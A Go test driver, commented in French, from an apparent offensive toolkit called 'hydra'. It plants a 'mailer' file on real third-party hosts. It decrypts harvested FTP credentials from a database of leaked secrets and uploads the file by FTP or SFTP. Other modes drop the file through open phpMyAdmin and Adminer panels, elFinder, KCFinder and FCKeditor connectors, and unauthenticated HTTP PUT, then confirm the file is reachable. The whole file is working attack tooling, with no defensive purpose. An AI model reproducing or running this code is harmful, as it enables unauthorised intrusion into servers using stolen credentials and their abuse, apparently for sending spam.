// verif exerce le depot mailer sur un hote reel, en utilisant les identifiants
// dechiffres depuis une base existante.
package main

import (
	"context"
	"flag"
	"fmt"
	"io"
	"log"
	"net/http"
	"net/url"
	"strings"

	"hydra/internal/ftp"
	"hydra/internal/mailer"
	"hydra/internal/store"
)

func main() {
	data := flag.String("data", "/var/lib/hydra", "repertoire de donnees")
	cible := flag.String("cible", "", "hote a tester (defaut: premier hote de la base)")
	casser := flag.Bool("casser-ftp", false, "pointer FTP sur un port mort pour forcer le repli SFTP")
	put := flag.Bool("put", false, "tester uniquement le depot par PUT sur -cible, sans identifiants")
	pmaMode := flag.Bool("pma", false, "tester le depot SQL sur un phpMyAdmin ouvert (-cible et -chemin)")
	adminer := flag.Bool("adminer", false, "tester le depot SQL sur un Adminer ouvert (-cible et -chemin)")
	endpoint := flag.String("endpoint", "", "connecteur a tester (elfinder, kcfinder, fckeditor) avec -cible et -chemin")
	cheminConnecteur := flag.String("chemin", "", "chemin du connecteur pour -endpoint")
	flag.Parse()

	ctx := context.Background()
	if *endpoint != "" {
		if *cible == "" || *cheminConnecteur == "" {
			log.Fatal("-cible et -chemin requis avec -endpoint")
		}
		lien, err := mailer.DeployerEndpoint(ctx, *cible, *cheminConnecteur, *endpoint)
		fmt.Printf("depot %s: %q err=%v\n", *endpoint, lien, err)
		if err != nil {
			return
		}
		reponse, err := http.Get(lien)
		if err == nil {
			corps, _ := io.ReadAll(io.LimitReader(reponse.Body, 60))
			reponse.Body.Close()
			fmt.Printf("verif: http=%d corps=%q\n", reponse.StatusCode, strings.TrimSpace(string(corps)))
		}
		depose, _ := url.Parse(lien)
		mailer.SupprimerEndpoint(*cible, *cheminConnecteur, depose.Path, *endpoint)
		reponse, err = http.Get(lien)
		if err == nil {
			fmt.Printf("apres suppression: http=%d\n", reponse.StatusCode)
			reponse.Body.Close()
		}
		return
	}
	if *pmaMode {
		if *cible == "" || *cheminConnecteur == "" {
			log.Fatal("-cible et -chemin requis avec -pma")
		}
		lien, err := mailer.DeployerPMApma(ctx, *cible, *cheminConnecteur)
		fmt.Printf("depot SQL pma: %q err=%v\n", lien, err)
		if err == nil {
			reponse, err := http.Get(lien)
			if err == nil {
				corps, _ := io.ReadAll(io.LimitReader(reponse.Body, 60))
				reponse.Body.Close()
				fmt.Printf("verif: http=%d corps=%q\n", reponse.StatusCode, strings.TrimSpace(string(corps)))
			}
		}
		return
	}
	if *adminer {
		if *cible == "" || *cheminConnecteur == "" {
			log.Fatal("-cible et -chemin requis avec -adminer")
		}
		lien, err := mailer.DeployerPMA(ctx, *cible, *cheminConnecteur)
		fmt.Printf("depot SQL: %q err=%v\n", lien, err)
		if err == nil {
			reponse, err := http.Get(lien)
			if err == nil {
				corps, _ := io.ReadAll(io.LimitReader(reponse.Body, 60))
				reponse.Body.Close()
				fmt.Printf("verif: http=%d corps=%q\n", reponse.StatusCode, strings.TrimSpace(string(corps)))
			}
		}
		return
	}
	if *put {
		if *cible == "" {
			log.Fatal("-cible requis avec -put")
		}
		dossier := "/"
		if *cheminConnecteur != "" {
			dossier = *cheminConnecteur
		}
		lien, err := mailer.DeployerPUT(ctx, *cible, dossier)
		fmt.Printf("depot PUT: %q err=%v\n", lien, err)
		if err != nil {
			return
		}
		reponse, err := http.Get(lien)
		if err == nil {
			corps, _ := io.ReadAll(io.LimitReader(reponse.Body, 60))
			reponse.Body.Close()
			fmt.Printf("verif: http=%d corps=%q\n", reponse.StatusCode, strings.TrimSpace(string(corps)))
		}
		chemin, _ := url.Parse(lien)
		mailer.SupprimerPUT(*cible, chemin.Path)
		reponse, err = http.Get(lien)
		if err == nil {
			fmt.Printf("apres suppression: http=%d\n", reponse.StatusCode)
			reponse.Body.Close()
		}
		return
	}
	st, err := store.Open(ctx, *data)
	if err != nil {
		log.Fatal(err)
	}
	defer st.Close()
	hits, err := st.Hits(ctx, 0, "", "", *cible, 200)
	if err != nil {
		log.Fatal(err)
	}
	if *cible == "" {
		for _, h := range hits {
			if h.Host != "" && h.Vuln != "mailer-php" {
				*cible = h.Host
				break
			}
		}
	}
	if *cible == "" {
		log.Fatal("aucun hote exploitable")
	}
	var hote, user, pass string
	for _, h := range hits {
		if h.Host != *cible {
			continue
		}
		nom, _, _ := strings.Cut(h.SecretRedacted, "=")
		valeur, err := st.Decrypt(h.SecretEnc)
		if err != nil || valeur == "" {
			continue
		}
		switch {
		case strings.HasPrefix(nom, "FTP_HOST"), strings.HasPrefix(nom, "FTP_SERVER"):
			hote = valeur
		case strings.HasPrefix(nom, "FTP_USER"), strings.HasPrefix(nom, "FTP_LOGIN"):
			user = valeur
		case strings.HasPrefix(nom, "FTP_PASS"):
			pass = valeur
		}
	}
	fmt.Printf("cible=%q hote=%q utilisateur=%q secret=%d caracteres\n", *cible, hote, user, len(pass))
	if hote == "" || user == "" || pass == "" {
		log.Fatal("identifiants FTP incomplets pour cet hote")
	}
	if *casser {
		ftp.Port = "2121"
		fmt.Println("FTP pointe sur 2121, repli SFTP attendu")
	}
	preuves := mailer.Preuves{Hote: hote, Utilisateur: user, Secret: pass}
	lien, err := mailer.Deployer(ctx, *cible, preuves)
	fmt.Printf("depot: %q err=%v\n", lien, err)
	if err != nil {
		return
	}
	reponse, err := http.Get(lien)
	if err == nil {
		corps, _ := io.ReadAll(io.LimitReader(reponse.Body, 60))
		reponse.Body.Close()
		fmt.Printf("verif: http=%d corps=%q\n", reponse.StatusCode, strings.TrimSpace(string(corps)))
	}
	chemin, _ := url.Parse(lien)
	mailer.Supprimer(preuves, chemin.Path)
	reponse, err = http.Get(lien)
	if err == nil {
		fmt.Printf("apres suppression: http=%d\n", reponse.StatusCode)
		reponse.Body.Close()
	}
}
